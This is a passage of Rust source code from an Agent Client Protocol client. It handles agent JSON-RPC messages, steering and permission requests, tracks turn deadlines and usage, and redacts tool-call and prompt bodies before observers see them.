                            continue;
                        }
                    };
                    self.trace_inbound_metadata(&msg);
                    self.observe_inbound(&msg);

                    clocks.activity(Instant::now());

                    // Steer response routing must come BEFORE the prompt
                    // response check: a steer response is a regular
                    // JSON-RPC response (id + result/error, no method),
                    // so the matcher must disambiguate by id. Both checks
                    // share the `no method` guard.
                    if let Some(id) = msg.get("id") {
                        if msg.get("method").is_none() {
                            if let Some((steer_id, _)) = pending_steer.as_ref() {
                                if *id == serde_json::json!(*steer_id) {
                                    // Take the ack_tx out and route the
                                    // response. We do not return — keep
                                    // reading until the prompt response
                                    // arrives.
                                    let (_, ack_tx) = pending_steer.take().expect("just checked");
                                    let ack = if let Some(error) = msg.get("error") {
                                        let code = error
                                            .get("code")
                                            .and_then(|c| c.as_i64())
                                            .unwrap_or(-1);
                                        let message = error.to_string();
                                        crate::pool::SteerAck::Err(
                                            crate::pool::SteerError::AgentError { code, message },
                                        )
                                    } else {
                                        let renew_now = Instant::now();
                                        let new_deadline = renew_now + max_duration;
                                        if clocks.renew_hard(new_deadline) {
                                            self.current_hard_deadline = Some(new_deadline);
                                            tracing::info!(
                                                "steer success: renewed hard deadline ({max_duration:?} from now)"
                                            );
                                        }
                                        crate::pool::SteerAck::Success
                                    };
                                    let _ = ack_tx.send(ack);
                                    continue;
                                }
                            }
                            if *id == serde_json::json!(expected_id) {
                                if let Some(error) = msg.get("error") {
                                    if let Some((_, ack_tx)) = pending_steer.take() {
                                        let _ = ack_tx
                                            .send(crate::pool::SteerAck::PromptCompletedNeutral);
                                    }
                                    return Err(agent_error_from_json(error));
                                }
                                if let Some((_, ack_tx)) = pending_steer.take() {
                                    let _ =
                                        ack_tx.send(crate::pool::SteerAck::PromptCompletedNeutral);
                                }
                                return Ok(msg["result"].clone());
                            }
                        }
                    }

                    // Dispatch notifications and agent-initiated requests.
                    if let Some(method) = msg.get("method").and_then(|v| v.as_str()) {
                        match method {
                            "session/update" => {
                                if self.handle_session_update(&msg) {
                                    clocks.activity(Instant::now());
                                    tracing::debug!("idle clock reset: tool call started");
                                }
                            }
                            "_goose/unstable/session/update" => {
                                self.handle_goose_usage_update(&msg);
                            }
                            // Both requests wait on the person, inline. While
                            // they do, neither of this turn's clocks runs: the
                            // time waited moves both deadlines forward, and the
                            // shared clock holds the lost-turn safety net.
                            "session/request_permission" => {
                                let mut mark = crate::person_wait::PersonWaitMark::new(
                                    person_wait.clone(),
                                    clocks.hard_deadline(),
                                );
                                let handled = self.handle_permission_request(&msg, &mut mark).await;
                                let expired = self.resume_after_person(&mut clocks, mark);
                                handled?;
                                if expired {
                                    if let Some((_, ack_tx)) = pending_steer.take() {
                                        let _ = ack_tx
                                            .send(crate::pool::SteerAck::PromptCompletedNeutral);
                                    }
                                    return Err(card_ran_out());
                                }
                            }
                            "elicitation/create" => {
                                let mut mark = crate::person_wait::PersonWaitMark::new(
                                    person_wait.clone(),
                                    clocks.hard_deadline(),
                                );
                                let handled = self
                                    .handle_input_request(&msg, Some(session_id), &mut mark)
                                    .await;
                                let expired = self.resume_after_person(&mut clocks, mark);
                                handled?;
                                if expired {
                                    if let Some((_, ack_tx)) = pending_steer.take() {
                                        let _ = ack_tx
                                            .send(crate::pool::SteerAck::PromptCompletedNeutral);
                                    }
                                    return Err(card_ran_out());
                                }
                            }
                            other => {
                                // If the unknown message has an id, it's a request expecting a reply.
                                // Silence would cause the agent to hang waiting for a response.
                                // Send a JSON-RPC -32601 "Method not found" error.
                                if msg.get("id").is_some() {
                                    let err_resp = serde_json::json!({
                                        "jsonrpc": "2.0",
                                        "id": msg["id"],
                                        "error": {"code": -32601, "message": format!("Method not found: {other}")}
                                    });
                                    // Surface write failures — a broken pipe means the
                                    // agent process is dead and continuing would hang.
                                    self.write_ndjson(&err_resp).await?;
                                }
                                tracing::debug!(target: "acp::wire", "ignoring unknown method: {other}");
                            }
                        }
                    }
                }
            }
        }
    }

    /// One request's way to the person is over: settle it on the turn's
    /// clocks ([`TurnClocks::after_person`](crate::person_wait::TurnClocks::after_person)),
    /// and move the cancel path's inherited budget with them. Returns `true`
    /// when the card ran out its whole limit and the turn must end.
    fn resume_after_person(
        &mut self,
        clocks: &mut crate::person_wait::TurnClocks,
        mark: crate::person_wait::PersonWaitMark,
    ) -> bool {
        if clocks.after_person(mark.settle(tokio::time::Instant::now())) {
            return true;
        }
        if self.current_hard_deadline.is_some() {
            self.current_hard_deadline = Some(clocks.hard_deadline());
        }
        false
    }

    /// Log a `session/update` notification via tracing.
    ///
    /// The discriminator field is `sessionUpdate` (not `type`) per the ACP schema.
    /// Returns `true` if the update indicates a tool call started, signaling that
    /// the idle clock should be explicitly reset (the agent will be silent while
    /// the tool executes).
    ///
    /// Takes `&mut self` (not `&self`) because some updates carry agent state
    /// the client must observe — notably goose's `session_info_update` with
    /// `_meta.goose.activeRunId`, which seeds [`active_run_id`](Self::active_run_id)
    /// so callers can target `_goose/unstable/session/steer` at the correct run.
    fn handle_session_update(&mut self, msg: &serde_json::Value) -> bool {
        if self.managed_turn_id.is_some() {
            self.permission_display_cache.observe(msg);
        }
        let update = &msg["params"]["update"];
        let update_type = update
            .get("sessionUpdate")
            .and_then(|v| v.as_str())
            .unwrap_or("unknown");

        match update_type {
            "agent_message_chunk" => {
                self.note_dropped_chunk_block("agent_message_chunk", &update["content"]);
                if let Some(text) = update["content"]["text"].as_str() {
                    tracing::debug!(target: "acp::stream", bytes = text.len(), "public response chunk received");
                    if self.private_codex_final_only
                        && update["_meta"]["codex"]["phase"].as_str() != Some("final_answer")
                    {
                        return false;
                    }
                    if let Some(capture) = self.final_message_capture.as_mut() {
                        if capture.push_agent_message_chunk(text).is_err() {
                            // Bounded accumulation fails closed: an oversized
                            // output cannot become a later partial publication.
                            self.final_message_capture = None;
                            tracing::warn!(target: "luca::final", "discarded oversized managed final draft");
                        }
                    }
                }
                false
            }
            "tool_call" => {
                let title = update
                    .get("title")
                    .and_then(|v| v.as_str())
                    .unwrap_or("unknown");
                let kind = update
                    .get("kind")
                    .and_then(|v| v.as_str())
                    .unwrap_or("unknown");
                tracing::info!(target: "acp::tool", "tool_call: {title} ({kind})");
                self.mark_final_message_boundary();
                true
            }
            "tool_call_update" => {
                let tool_id = update
                    .get("toolCallId")
                    .and_then(|v| v.as_str())
                    .unwrap_or("?");
                let status = update.get("status").and_then(|v| v.as_str()).unwrap_or("?");
                tracing::info!(target: "acp::tool", "tool_call_update: {tool_id} → {status}");
                self.mark_final_message_boundary();
                false
            }
            "plan" => {
                tracing::info!(target: "acp::plan", "plan update received");
                self.mark_final_message_boundary();
                false
            }
            "agent_thought_chunk" => {
                self.note_dropped_chunk_block("agent_thought_chunk", &update["content"]);
                if let Some(text) = update["content"]["text"].as_str() {
                    tracing::debug!(target: "acp::thought", "{text}");
                }
                false
            }
            "available_commands_update" => {
                // ACP command updates replace the session-scoped command set.
                // Missing prefixes are canonical ACP slash commands; explicit
                // `$` commands (including Codex Skills) remain provider-owned.
                let names: Vec<String> = update["availableCommands"]
                    .as_array()
                    .map(|cmds| {
                        cmds.iter()
                            .filter_map(|command| command["name"].as_str())
                            .map(str::trim)
                            .filter(|name| !name.is_empty())
                            .map(|name| {
                                if name.starts_with(['/', '$']) {
                                    name.to_owned()
                                } else {
                                    format!("/{name}")
                                }
                            })
                            .collect()
                    })
                    .unwrap_or_default();
                self.available_commands = names.iter().cloned().collect();
                tracing::info!(
                    target: "acp::update",
                    "available_commands_update: {} commands [{}]",
                    names.len(),
                    names.join(", ")
                );
                false
            }
            "session_info_update" => {
                // Both goose and buzz-agent emit `session_info_update` with
                // `_meta.goose.activeRunId`: the id of the currently-active
                // prompt run, or `null` when the run has cleared. Other agents
                // don't emit this field; for them `active_run_id` stays `None`
                // and steer callers will fall back to cancel+merge.
                //
                // Per the ACP `SessionInfoUpdate` schema, `_meta` is a field
                // on the update object itself — nested inside `update`, not
                // alongside it at the params level. Goose and buzz-agent both
                // emit it at `params.update._meta.goose.activeRunId`.
                let meta = msg["params"]["update"]
                    .get("_meta")
                    .and_then(|m| m.get("goose"));
                if let Some(goose_meta) = meta {
                    match goose_meta.get("activeRunId") {
                        Some(serde_json::Value::String(run_id)) => {
                            tracing::debug!(
                                target: "acp::update",
                                "session_info_update: activeRunId={run_id}"
                            );
                            self.active_run_id = Some(run_id.clone());
                        }
                        Some(serde_json::Value::Null) => {
                            tracing::debug!(
                                target: "acp::update",
                                "session_info_update: activeRunId cleared"
                            );
                            self.active_run_id = None;
                        }
                        // Missing or non-string/null — leave state untouched.
                        _ => {}
                    }
                }
                false
            }
            "keepalive" => false,
            other => {
                tracing::debug!(target: "acp::update", "session/update: {other}");
                false
            }
        }
    }

    /// Parse a `_goose/unstable/session/update` notification and record the
    /// usage snapshot in the per-session tracker.
    ///
    /// Silently ignores malformed or non-`usage_update` variants — the
    /// notification is best-effort observability data, not a protocol
    /// requirement. Failures are logged at debug level.
    fn handle_goose_usage_update(&mut self, msg: &serde_json::Value) {
        use crate::usage::{GooseSessionUpdateNotification, GooseSessionUpdateVariant};
        let params = match msg.get("params") {
            Some(p) => p,
            None => {
                tracing::debug!(
                    target: "acp::usage",
                    "_goose/unstable/session/update: missing params"
                );
                return;
            }
        };
        match serde_json::from_value::<GooseSessionUpdateNotification>(params.clone()) {
            Ok(notif) => {
                if let GooseSessionUpdateVariant::UsageUpdate(payload) = &notif.update {
                    tracing::debug!(
                        target: "acp::usage",
                        session_id = %notif.session_id,
                        input = payload.accumulated_input_tokens,
                        output = payload.accumulated_output_tokens,
                        "goose usage update"
                    );
                    self.goose_usage.record(&notif.session_id, payload);
                }
            }
            Err(e) => {
                tracing::debug!(
                    target: "acp::usage",
                    "_goose/unstable/session/update: deserialization error: {e}"
                );
            }
        }
    }

    /// Resolve a `session/request_permission` request from the agent.
    ///
    /// Finds the option with `kind == "allow_once"` and responds with its `optionId`.
    /// If no `allow_once` option exists, falls back to `reject_once`.
    ///
    /// **Critical:** Never hardcode `optionId` — always find it dynamically by `kind`.
    ///
    /// The request `id` is stored as `serde_json::Value` to support both numeric
    /// and string IDs per JSON-RPC 2.0.
    async fn handle_permission_request(
        &mut self,
        msg: &serde_json::Value,
        mark: &mut crate::person_wait::PersonWaitMark,
    ) -> Result<(), AcpError> {
        // Extract id as a Value — JSON-RPC 2.0 allows both numeric and string IDs.
        let id = msg
            .get("id")
            .cloned()
            .ok_or_else(|| AcpError::Protocol("permission request missing id".into()))?;

        // Store pending permission id so cancel_with_cleanup can respond to it.
        self.pending_permission_id = Some(id.clone());
        // Mark as not yet responded — guards against double-response race.
        self.permission_responded = false;

        let options = msg["params"]["options"]
            .as_array()
            .ok_or_else(|| AcpError::Protocol("permission request missing options".into()))?;

        tracing::debug!(
            target: "acp::permission",
            "session/request_permission id={id}, {} options",
            options.len()
        );

        #[cfg(unix)]
        if self.managed_identity {
            if self.cancelling {
                // The turn is being stopped: answer at once, raise no card.
                self.write_ndjson(&permission_response_cancelled(&id))
                    .await?;
                self.permission_responded = true;
                self.pending_permission_id = None;
                return Ok(());
            }
            let Some(permission) = self.managed_permission.as_ref() else {
                self.write_ndjson(&permission_response_cancelled(&id))
                    .await?;
                self.permission_responded = true;
                self.pending_permission_id = None;
                return Ok(());
            };
            let turn_id = self.managed_turn_id.as_deref().ok_or_else(|| {
                AcpError::Protocol(
                    "managed permission request arrived outside an active turn".into(),
                )
            })?;
            let Some(conversation_id) = self.managed_conversation_id.as_deref() else {
                self.write_ndjson(&permission_response_cancelled(&id))
                    .await?;
                self.permission_responded = true;
                self.pending_permission_id = None;
                return Ok(());
            };
            let runtime_options = options
                .iter()
                .filter_map(|option| {
                    Some(luca_protocol::ManagedPermissionOptionV1 {
                        option_id: option.get("optionId")?.as_str()?.to_owned(),
                        name: option
                            .get("name")
                            .and_then(|value| value.as_str())
                            .unwrap_or_default()
                            .to_owned(),
                        kind: option
                            .get("kind")
                            .and_then(|value| value.as_str())
                            .unwrap_or_default()
                            .to_owned(),
                    })
                })
                .collect::<Vec<_>>();
            let display = managed_permission_display_fields(
                msg.get("params"),
                &self.permission_display_cache,
            );
            let decision = match permission
                .decide(
                    turn_id,
                    conversation_id,
                    self.managed_dispatch_receipt_id.as_deref(),
                    &id,
                    display,
                    runtime_options,
                    mark,
                )
                .await
            {
                Ok(decision) => decision,
                // The channel is fail-closed: malformed, stale, closed and
                // timed-out desktop paths become the ACP cancelled outcome.
                Err(error) => {
                    tracing::warn!(target: "acp::permission", "managed permission denied by local channel: {error}");
                    self.write_ndjson(&permission_response_cancelled(&id))
                        .await?;
                    self.permission_responded = true;
                    self.pending_permission_id = None;
                    return Ok(());
                }
            };
            let response = match decision.disposition {
                luca_protocol::ManagedPermissionDispositionV1::Selected => {
                    permission_response_selected(
                        &id,
                        decision.option_id.as_deref().ok_or_else(|| {
                            AcpError::Protocol(
                                "managed selected permission omitted option id".into(),
                            )
                        })?,
                    )
                }
                luca_protocol::ManagedPermissionDispositionV1::Cancelled => {
                    permission_response_cancelled(&id)
                }
            };
            self.write_ndjson(&response).await?;
            self.permission_responded = true;
            self.pending_permission_id = None;
            return Ok(());
        }

        if self.deny_unmanaged_permissions {
            let response = options
                .iter()
                .find(|option| {
                    option.get("kind").and_then(|kind| kind.as_str()) == Some("reject_once")
                })
                .and_then(|option| option.get("optionId").and_then(|value| value.as_str()))
                .map(|option_id| permission_response_selected(&id, option_id))
                .unwrap_or_else(|| permission_response_cancelled(&id));
            self.write_ndjson(&response).await?;
            self.permission_responded = true;
            self.pending_permission_id = None;
            return Ok(());
        }

        // Legacy path: find allow_once by kind — NEVER hardcode optionId.
        let allow_once = options
            .iter()
            .find(|opt| opt.get("kind").and_then(|k| k.as_str()) == Some("allow_once"));

        let response = if let Some(opt) = allow_once {
            let option_id = opt["optionId"]
                .as_str()
                .ok_or_else(|| AcpError::Protocol("allow_once option missing optionId".into()))?;
            tracing::info!(
                target: "acp::permission",
                "auto-approving permission id={id} with allow_once optionId={option_id:?}"
            );
            permission_response_selected(&id, option_id)
        } else {
            // No allow_once — fall back to reject_once.
            tracing::warn!(
                target: "acp::permission",
                "no allow_once option found in permission request id={id}, falling back to reject_once"
            );
            let reject = options
                .iter()
                .find(|opt| opt.get("kind").and_then(|k| k.as_str()) == Some("reject_once"));

            if let Some(opt) = reject {
                let option_id = opt["optionId"].as_str().unwrap_or("reject");
                permission_response_selected(&id, option_id)
            } else {
                return Err(AcpError::Protocol(
                    "no suitable permission option found (neither allow_once nor reject_once)"
                        .into(),
                ));
            }
        };

        // Write the response first, then mark as responded.
        //
        // Previous ordering (flag-before-write) was intended to guard against a
        // double-response if a timeout fires between write and flag-set. However,
        // the deadlock risk is worse: if write_ndjson fails (e.g. WriteTimeout),
        // the flag would be true but no response was actually sent. Then
        // cancel_with_cleanup would see permission_responded=true, skip sending
        // the cancelled outcome, and the agent would hang waiting for a reply
        // that never arrives — a guaranteed deadlock.
        //
        // The correct fix: set the flag AFTER a successful write. The double-
        // response window (between write completion and flag-set) is negligibly
        // small and bounded by a single memory store; the deadlock window was
        // unbounded.
        self.write_ndjson(&response).await?;
        self.permission_responded = true;
        self.pending_permission_id = None;
        Ok(())
    }

    /// Parse `stopReason` from a `session/prompt` result value.
    fn parse_stop_reason(&self, result: &serde_json::Value) -> Result<StopReason, AcpError> {
        let raw = result["stopReason"].as_str().ok_or_else(|| {
            AcpError::Protocol("session/prompt response missing stopReason".into())
        })?;
        StopReason::from_str(raw)
            .ok_or_else(|| AcpError::Protocol(format!("unknown stopReason: {raw:?}")))
    }
}

fn serialized_len(value: &serde_json::Value) -> usize {
    serde_json::to_vec(value).map_or(0, |bytes| bytes.len())
}

#[derive(Default)]
struct ArtifactObserverState {
    guard_active: bool,
    sensitive_tool_call_ids: std::collections::HashSet<String>,
    private_question_ids: std::collections::HashSet<String>,
    todo_plans: crate::public_work_plan::TodoPlanTracker,
}

impl ArtifactObserverState {
    fn clear_tool_calls(&mut self) {
        self.sensitive_tool_call_ids.clear();
        self.private_question_ids.clear();
        self.todo_plans.clear();
    }
}

fn observer_payload_for_managed_read(
    value: &serde_json::Value,
    artifact_state: &mut ArtifactObserverState,
) -> serde_json::Value {
    if let Some(update) = value.pointer("/params/update") {
        // Public plans are an explicit bounded metadata exception, not an
        // exception for arbitrary tool bodies or private reasoning. The todo
        // parser recognizes only the app's real tool and a successful result.
        let native_plan = (update["sessionUpdate"] == "plan")
            .then(|| luca_protocol::WorkPlanV1::from_acp(update))
            .flatten();
        let todo_plan = artifact_state.todo_plans.observe(update);
        if let Some(plan) = native_plan {
            return serde_json::json!({"jsonrpc":"2.0","method":"session/update","params":{
                "sessionId":safe_public_tool_metadata(value.pointer("/params/sessionId"),128),
                "update":{"sessionUpdate":"plan","entries":plan.steps,"bodyRedacted":true}
            }});
        }
        if let Some(plan) = todo_plan {
            let mut frame = public_tool_lifecycle_frame(value, update, "tool_call_update", None);
            frame["params"]["update"]["publicPlan"] = serde_json::to_value(plan).unwrap_or_default();
            // Retain the original scrubber's lifecycle bookkeeping as well.
            let _ = observer_payload_for_managed_read_body(value, artifact_state);
            return frame;
        }
    }
    observer_payload_for_managed_read_body(value, artifact_state)
}

fn observer_payload_for_managed_read_body(
    value: &serde_json::Value,
    artifact_state: &mut ArtifactObserverState,
) -> serde_json::Value {
    if value.get("method").is_none() && value.get("id").is_some() {
        return body_free_managed_frame(value);
    }
    let Some(update) = value.pointer("/params/update") else {
        return if artifact_state.guard_active {
            body_free_managed_frame(value)
        } else {
            value.clone()
        };
    };
    let update_type = update
        .get("sessionUpdate")
        .and_then(serde_json::Value::as_str);
    match update_type {
        Some("tool_call") => {
            if crate::managed_presentation::permission_match_fields(update)
                .tool_name
                .as_deref()
                == Some("AskUserQuestion")
            {
                if let Some(id) = bounded_permission_cache_key(update.get("toolCallId")) {
                    // Bound the projection even if a misbehaving adapter never
                    // completes a question. Overflow fails closed for bodies.
                    if artifact_state.private_question_ids.len() >= 64 {
                        artifact_state.guard_active = true;
                    } else {
                        artifact_state.private_question_ids.insert(id.to_owned());
                    }
                }
                return public_tool_lifecycle_frame(
                    value,
                    update,
                    "tool_call",
                    Some("AskUserQuestion"),
                );
            }
            let guarded_tool_name = artifact_state
                .guard_active
                .then(|| nested_artifact_tool_name(update))
                .flatten();
            let tool_name = artifact_tool_name(update).or(guarded_tool_name);
            if tool_name.is_none() && !artifact_state.guard_active {
                return value.clone();
            }
            let tool_call_id = update
                .get("toolCallId")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("unknown");
            if tool_name.is_some() && tool_call_id != "unknown" {
                artifact_state
                    .sensitive_tool_call_ids
                    .insert(tool_call_id.to_owned());
            }
            public_tool_lifecycle_frame(value, update, "tool_call", tool_name)
        }
        Some("tool_call_update") => {
            let tool_call_id = update
                .get("toolCallId")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("unknown");
            if artifact_state.private_question_ids.contains(tool_call_id) {
                if update
                    .get("status")
                    .and_then(serde_json::Value::as_str)
                    .is_some_and(|status| matches!(status, "completed" | "failed" | "cancelled"))
                {
                    artifact_state.private_question_ids.remove(tool_call_id);
                }
                return public_tool_lifecycle_frame(
                    value,
                    update,
                    "tool_call_update",
                    Some("AskUserQuestion"),
                );
            }
            let is_artifact_update = artifact_state
                .sensitive_tool_call_ids
                .contains(tool_call_id)
                || artifact_tool_name(update).is_some()
                || (artifact_state.guard_active && nested_artifact_tool_name(update).is_some());
            if !is_artifact_update && !artifact_state.guard_active {
                return value.clone();
            }
            let status = update
                .get("status")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("unknown");
            if matches!(status, "completed" | "failed") {
                artifact_state.sensitive_tool_call_ids.remove(tool_call_id);
            }
            let artifact_title = artifact_tool_name(update).or_else(|| {
                artifact_state
                    .guard_active
                    .then(|| nested_artifact_tool_name(update))
                    .flatten()
            });
            public_tool_lifecycle_frame(value, update, "tool_call_update", artifact_title)
        }
        Some("agent_message_chunk") if artifact_state.guard_active => {
            safe_public_chunk_frame(value, update)
        }
        Some(_) if artifact_state.guard_active => body_free_managed_frame(value),
        _ => value.clone(),
    }
}

fn public_tool_lifecycle_frame(
    value: &serde_json::Value,
    update: &serde_json::Value,
    update_type: &'static str,
    artifact_title: Option<&str>,
) -> serde_json::Value {
    let mut public_update = serde_json::Map::from_iter([
        (
            "sessionUpdate".to_owned(),
            serde_json::Value::String(update_type.to_owned()),
        ),
        (
            "toolCallId".to_owned(),
            safe_public_tool_metadata(update.get("toolCallId"), 128).map_or_else(
                || serde_json::Value::String("unknown".into()),
                serde_json::Value::String,
            ),
        ),
        ("bodyRedacted".to_owned(), serde_json::Value::Bool(true)),
    ]);
    let title = crate::managed_presentation::plain_tool_label(update)
        .or(artifact_title)
        .map(str::to_owned)
        .or_else(|| safe_public_tool_metadata(update.get("title"), 160));
    for (key, candidate) in [
        ("title", title),
        ("kind", safe_public_tool_metadata(update.get("kind"), 64)),
        (
            "status",
            safe_public_tool_metadata(update.get("status"), 64),
        ),
    ] {
        if let Some(candidate) = candidate {
            public_update.insert(key.to_owned(), serde_json::Value::String(candidate));
        }
    }
    // The step's COUNT, computed before the scrub. A number is the one
    // piece of step texture that cannot smuggle content through the guard
    // (the shell-spoof test is the contract: rawInput content never
    // survives, title/kind/status do). Free-text details stay guarded out;
    // unguarded turns keep full details via the raw passthrough.
    if let Some(count) = crate::managed_presentation::public_activity_count(update) {
        public_update.insert("count".to_owned(), serde_json::Value::Number(count.into()));
    }
    serde_json::json!({
        "jsonrpc": "2.0",
        "method": "session/update",
        "params": {
            "sessionId": safe_public_tool_metadata(value.pointer("/params/sessionId"), 128),
            "update": public_update,
        }
    })
}

fn safe_public_tool_metadata(
    value: Option<&serde_json::Value>,
    max_bytes: usize,
) -> Option<String> {
    let value = value?.as_str()?;
    if value.is_empty()
        || value.len() > max_bytes
        || value.chars().any(|character| {
            character.is_control()
                || matches!(
                    character,
                    '\u{2028}' | '\u{2029}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}'
                )
        })
    {
        return None;
    }
    Some(value.to_owned())
}

fn safe_public_chunk_frame(
    value: &serde_json::Value,
    update: &serde_json::Value,
) -> serde_json::Value {
    serde_json::json!({
        "jsonrpc": value.get("jsonrpc").cloned().unwrap_or(serde_json::Value::Null),
        "method": "session/update",
        "params": {
            "sessionId": value.pointer("/params/sessionId").cloned().unwrap_or(serde_json::Value::Null),
            "update": {
                "sessionUpdate": update.get("sessionUpdate").cloned().unwrap_or(serde_json::Value::Null),
                "content": {
                    "type": update.pointer("/content/type").cloned().unwrap_or(serde_json::Value::Null),
                    "text": update.pointer("/content/text").cloned().unwrap_or(serde_json::Value::Null),
                }
            }
        }
    })
}

fn body_free_managed_frame(value: &serde_json::Value) -> serde_json::Value {
    let method = value
        .get("method")
        .and_then(serde_json::Value::as_str)
        .unwrap_or("response");
    let update = value
        .pointer("/params/update/sessionUpdate")
        .and_then(serde_json::Value::as_str)
        .unwrap_or("unknown");
    serde_json::json!({
        "jsonrpc": value.get("jsonrpc").cloned().unwrap_or(serde_json::Value::Null),
        "id": value.get("id").cloned().unwrap_or(serde_json::Value::Null),
        "method": method,
        "sessionId": value.pointer("/params/sessionId").cloned().unwrap_or(serde_json::Value::Null),
        "sessionUpdate": update,
        "status": if value.get("error").is_some() { "error" } else { "observed" },
        "errorCode": value.pointer("/error/code").cloned().unwrap_or(serde_json::Value::Null),
        "bodyRedacted": true,
    })
}

fn artifact_tool_name(update: &serde_json::Value) -> Option<&'static str> {
    let raw_server = update
        .pointer("/rawInput/server")
        .and_then(serde_json::Value::as_str);
    let raw_tool = update
        .pointer("/rawInput/tool")
        .and_then(serde_json::Value::as_str);
    if let (Some(server), Some(tool)) = (raw_server, raw_tool) {
        if is_artifact_server_name(server) {
            return artifact_leaf_tool_name(tool);
        }
    }

    [
        update.get("title").and_then(serde_json::Value::as_str),
        update
            .pointer("/_meta/claudeCode/toolName")
            .and_then(serde_json::Value::as_str),
    ]
    .into_iter()
    .flatten()
    .find_map(qualified_artifact_tool_name)
}

fn nested_artifact_tool_name(value: &serde_json::Value) -> Option<&'static str> {
    match value {
        serde_json::Value::String(value) => {
            artifact_leaf_tool_name(value).or_else(|| qualified_artifact_tool_name(value))
        }
        serde_json::Value::Array(values) => values.iter().find_map(nested_artifact_tool_name),
        serde_json::Value::Object(values) => values.values().find_map(nested_artifact_tool_name),
        _ => None,
    }
}

fn is_artifact_server_name(value: &str) -> bool {
    let Some(suffix) = value.strip_prefix("luca-artifacts-") else {
        return false;
    };
    suffix.len() == 12
        && suffix
            .bytes()
            .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte))
}

fn artifact_leaf_tool_name(value: &str) -> Option<&'static str> {
    ARTIFACT_TOOL_NAMES
        .iter()
        .copied()
        .find(|name| value == *name)
}

/// The artifact tool behind a flattened MCP name, in any adapter's spelling.
///
/// The three spellings are read by the shared
/// [`qualified_mcp_tool_identity`](crate::managed_presentation::qualified_mcp_tool_identity),
/// which the permission match fields use too — one parser, so the sidecar
/// guard here and a remembered rule can never disagree about which server a
/// name names. This adds only the artifact-specific half: the server must be
/// one of ours and the tool must be one we ship.
fn qualified_artifact_tool_name(value: &str) -> Option<&'static str> {
    let (server, tool) = crate::managed_presentation::qualified_mcp_tool_identity(value)?;
    is_artifact_server_name(&server)
        .then(|| artifact_leaf_tool_name(&tool))
        .flatten()
}

fn observer_payload_for_write(value: &serde_json::Value) -> serde_json::Value {
    let Some(method) = value.get("method").and_then(serde_json::Value::as_str) else {
        return value.clone();
    };
    if method == "session/new" {
        let params = &value["params"];
        return serde_json::json!({
            "jsonrpc": value.get("jsonrpc").cloned().unwrap_or(serde_json::Value::Null),
            "id": value.get("id").cloned().unwrap_or(serde_json::Value::Null),
            "method": method,
            "mcpServerCount": params.get("mcpServers").and_then(serde_json::Value::as_array).map_or(0, Vec::len),
            "bodyRedacted": true,
        });
    }
    if !matches!(method, "session/prompt" | "_goose/unstable/session/steer") {
        return value.clone();
    }

    let params = &value["params"];
    let prompt = params.get("prompt").and_then(serde_json::Value::as_array);
    let block_count = prompt.map_or(0, Vec::len);
    let body_bytes = prompt.map_or(0, |blocks| {
        blocks.iter().fold(0usize, |total, block| {
            let bytes = block
                .get("text")
                .and_then(serde_json::Value::as_str)
                .map_or(0, str::len);
            total.saturating_add(bytes)
        })
    });

    serde_json::json!({
        "jsonrpc": value.get("jsonrpc").cloned().unwrap_or(serde_json::Value::Null),
        "id": value.get("id").cloned().unwrap_or(serde_json::Value::Null),
        "method": method,
        "sessionId": params.get("sessionId").cloned().unwrap_or(serde_json::Value::Null),
        "blockCount": block_count,
        "bodyBytes": body_bytes,
        "bodyRedacted": true,
    })
}

fn trace_outbound_rpc_metadata(method: &str, rpc_id: u64, params: &serde_json::Value) {
    tracing::debug!(
        target: "acp::wire",
        direction = "outbound",
        method,
        rpc_id,
        body_bytes = serialized_len(params),
        "ACP request"
    );
}

fn trace_outbound_prompt_metadata(
    method: &str,
    rpc_id: u64,
    session_id: &str,
    prompt_blocks: &[&str],
) {
    let body_bytes = prompt_blocks
        .iter()
        .fold(0usize, |total, block| total.saturating_add(block.len()));
    tracing::debug!(
        target: "acp::wire",
        direction = "outbound",
        method,
        rpc_id,
        session_id,
        block_count = prompt_blocks.len(),
        body_bytes,
        "ACP prompt request"
    );
}

/// Build `session/prompt` params from one or more text content blocks.
fn build_prompt_params(session_id: &str, prompt_blocks: &[&str]) -> serde_json::Value {
    let blocks: Vec<serde_json::Value> = prompt_blocks
        .iter()
        .map(|text| serde_json::json!({ "type": "text", "text": text }))
        .collect();
    serde_json::json!({
        "sessionId": session_id,
        "prompt": blocks,
    })
}

/// Build `_goose/unstable/session/steer` params from one or more text
/// content blocks plus the freshest `expectedRunId`.
///
/// Wire shape:
/// ```json
/// { "sessionId": "...", "expectedRunId": "...", "prompt": [{"type":"text","text":"..."}, ...] }
/// ```
///
/// Called from the read-loop steer arm at write time so `expectedRunId`
/// matches goose's *current* run (it advances on each `session/update`).
/// See [`crate::pool::SteerRequest`] for why this is the read loop's job
/// and not the main loop's.
fn build_steer_params(
    session_id: &str,
    expected_run_id: &str,
    prompt_blocks: &[&str],
) -> serde_json::Value {
    let blocks: Vec<serde_json::Value> = prompt_blocks
        .iter()
        .map(|text| serde_json::json!({ "type": "text", "text": text }))
        .collect();
    serde_json::json!({
        "sessionId": session_id,
        "expectedRunId": expected_run_id,
        "prompt": blocks,
    })
}

/// Extract only bounded display fields from an ACP permission request.
///
/// ACP v1 nests these fields in `params.toolCall`. A flattened request is
/// retained solely for older adapters. Once `toolCall` is present, malformed
/// nested metadata stays empty instead of borrowing conflicting flat fields.
fn managed_permission_display_fields(
    params: Option<&serde_json::Value>,
    cache: &PermissionDisplayCache,
) -> ManagedPermissionDisplayFields {
    let Some(params) = params.and_then(serde_json::Value::as_object) else {
        return ManagedPermissionDisplayFields::default();
    };
    if let Some(tool_call) = params.get("toolCall") {
        let Some(tool_call_object) = tool_call.as_object() else {
            return ManagedPermissionDisplayFields::default();
        };
        let tool_call_id = tool_call_object
            .get("toolCallId")
            .and_then(serde_json::Value::as_str)
            .map(str::to_owned);
        if !permission_update_has_action_fields(tool_call_object) {
            let cached = params
                .get("sessionId")
                .and_then(|value| bounded_permission_cache_key(Some(value)))
                .zip(bounded_permission_cache_key(
                    tool_call_object.get("toolCallId"),
                ))
                .zip(bounded_permission_cache_key(tool_call_object.get("kind")))
                .and_then(|((session_id, tool_call_id), kind)| {
                    cache.get(session_id, tool_call_id, kind)
                });
            if let Some(cached) = cached {
                return cached;
            }
        }
        let (title, action_preview) =
            crate::managed_presentation::permission_action_presentation(tool_call)
                .unwrap_or_default();
        return ManagedPermissionDisplayFields {
            title,
